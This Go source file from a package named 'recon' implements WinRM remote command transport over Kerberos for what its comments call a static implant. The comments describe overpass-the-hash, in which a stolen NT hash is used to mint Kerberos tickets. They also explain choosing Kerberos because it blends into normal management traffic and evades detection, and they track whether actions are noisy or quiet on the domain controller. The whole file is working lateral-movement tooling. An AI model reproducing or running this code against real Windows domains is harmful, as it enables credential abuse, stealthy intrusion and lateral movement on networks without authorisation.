package recon

import (
	"crypto/tls"
	"crypto/x509"
	"fmt"
	"io"
	"net"
	"net/http"
	"strings"
	"time"

	"github.com/jcmturner/gokrb5/v8/client"
	"github.com/jcmturner/gokrb5/v8/spnego"
	"github.com/masterzen/winrm"
	"github.com/masterzen/winrm/soap"

	"internal/sync-mesh/pkg/krbauth"
)

// WinRM over Kerberos (SPNEGO/Negotiate).
//
// masterzen/winrm ships a Kerberos transport that shells out to an external
// `kinit`/GSSAPI stack, which is not an option for a cross-compiled static implant.
// This file instead implements the library's `winrm.Transporter` interface over
// gokrb5's SPNEGO HTTP client, with ticket acquisition delegated to pkg/krbauth
// (ccache · keytab · NT hash → overpass-the-hash · password).
//
// Why Kerberos matters here even though NTLM pass-the-hash already works: estates
// that disable NTLM on WinRM listeners — increasingly the default on hardened
// domains — leave Kerberos as the only path, and a Kerberos logon blends into
// normal management traffic where an NTLM logon is itself the anomaly (see the
// paired Sigma rule). The credential form is unchanged: the same NT hash that
// drives NTLM PtH mints a TGT via RC4-HMAC.
//
// Unlike NTLM, Kerberos authenticates the REQUEST, not the connection, so there is
// no connection-affinity requirement and no three-leg handshake to serialise.

// krbTransporter is a winrm.Transporter that authenticates each request with a
// Kerberos AP-REQ wrapped in SPNEGO.
type krbTransporter struct {
	krb5 *client.Client
	spn  string
	dial func(network, addr string) (net.Conn, error)

	cl  *spnego.Client
	url string
}

// Transport builds the HTTP stack and the SPNEGO client for one endpoint.
func (k *krbTransporter) Transport(endpoint *winrm.Endpoint) error {
	dial := (&net.Dialer{Timeout: 30 * time.Second, KeepAlive: 30 * time.Second}).Dial
	if k.dial != nil {
		dial = k.dial
	}
	base := &http.Transport{
		Proxy: http.ProxyFromEnvironment,
		//nolint:gosec // G402: --insecure is an explicit lab opt-in, surfaced at the command layer
		TLSClientConfig: &tls.Config{
			InsecureSkipVerify: endpoint.Insecure,
			ServerName:         endpoint.TLSServerName,
		},
		Dial:                  dial,
		ResponseHeaderTimeout: endpoint.Timeout,
	}
	if len(endpoint.CACert) > 0 {
		pool := x509.NewCertPool()
		if !pool.AppendCertsFromPEM(endpoint.CACert) {
			return fmt.Errorf("winrm: no usable certificate found in the supplied CA PEM")
		}
		base.TLSClientConfig.RootCAs = pool
	}
	k.url = endpointURL(endpoint)
	k.cl = spnego.NewClient(k.krb5, &http.Client{Transport: base}, k.spn)
	return nil
}

// Post sends one SOAP envelope with a SPNEGO Authorization header.
func (k *krbTransporter) Post(_ *winrm.Client, request *soap.SoapMessage) (string, error) {
	if k.cl == nil || k.url == "" {
		return "", fmt.Errorf("winrm: kerberos transport not initialised")
	}
	req, err := http.NewRequest(http.MethodPost, k.url, strings.NewReader(request.String()))
	if err != nil {
		return "", fmt.Errorf("winrm: build request: %w", err)
	}
	req.Header.Set("Content-Type", "application/soap+xml;charset=UTF-8")

	resp, err := k.cl.Do(req)
	if err != nil {
		return "", fmt.Errorf("winrm: kerberos: %w", krbHint(err, k.spn))
	}
	defer func() { _ = resp.Body.Close() }()

	raw, readErr := io.ReadAll(resp.Body)
	if resp.StatusCode != http.StatusOK {
		if resp.StatusCode == http.StatusUnauthorized {
			return "", fmt.Errorf("winrm: kerberos authentication failed (401) for SPN %q — "+
				"the ticket was rejected, the SPN may not match the registered one, "+
				"or the listener requires CredSSP", k.spn)
		}
		return "", fmt.Errorf("winrm: http error %d: %s", resp.StatusCode, truncate(string(raw), 512))
	}
	if readErr != nil {
		return "", fmt.Errorf("winrm: read response: %w", readErr)
	}
	if ct := resp.Header.Get("Content-Type"); !strings.Contains(ct, "application/soap+xml") {
		return "", fmt.Errorf("winrm: unexpected content type %q (not a WS-Management endpoint?)", ct)
	}
	return string(raw), nil
}

// krbHint turns the three Kerberos failures an operator actually hits into
// actionable text. The underlying error is preserved; only context is added.
func krbHint(err error, spn string) error {
	if err == nil {
		return nil
	}
	msg := strings.ToLower(err.Error())
	switch {
	case strings.Contains(msg, "skew"):
		return fmt.Errorf("%w — clock skew: Kerberos rejects tickets outside ~5 minutes of the KDC's time", err)
	case strings.Contains(msg, "server not found") || strings.Contains(msg, "s_principal_unknown"):
		return fmt.Errorf("%w — SPN %q is not registered; address the host by the name its SPN uses "+
			"(an IP literal or CNAME has no SPN)", err, spn)
	case strings.Contains(msg, "etype") || strings.Contains(msg, "encryption type"):
		return fmt.Errorf("%w — encryption type refused: overpass-the-hash needs RC4-HMAC to be "+
			"accepted for the AS-REQ; on an AES-only account use a ccache or the password", err)
	default:
		return err
	}
}

// newKerberosTransportDecorator resolves a ticket and returns the decorator the
// WinRM client uses. The credential source is reported so the command layer can
// tell the operator whether an AS-REQ was sent (observable on the DC) or an
// existing ccache ticket was reused (quiet).
func newKerberosTransportDecorator(cfg WinRMDialConfig) (func() winrm.Transporter, krbauth.Source, error) {
	kc := krbauth.Config{
		User:       cfg.User,
		Realm:      cfg.Realm,
		KDC:        cfg.KDC,
		CCachePath: cfg.CCache,
		KeytabPath: cfg.Keytab,
		NTHash:     cfg.NTHash,
		Password:   cfg.Password,
	}
	krb5, src, err := krbauth.Resolve(kc)
	if err != nil {
		return nil, "", err
	}
	spn := cfg.SPN
	if spn == "" {
		spn = krbauth.DefaultSPN(cfg.Host)
	}
	dial := cfg.Dial
	return func() winrm.Transporter {
		return &krbTransporter{krb5: krb5, spn: spn, dial: dial}
	}, src, nil
}
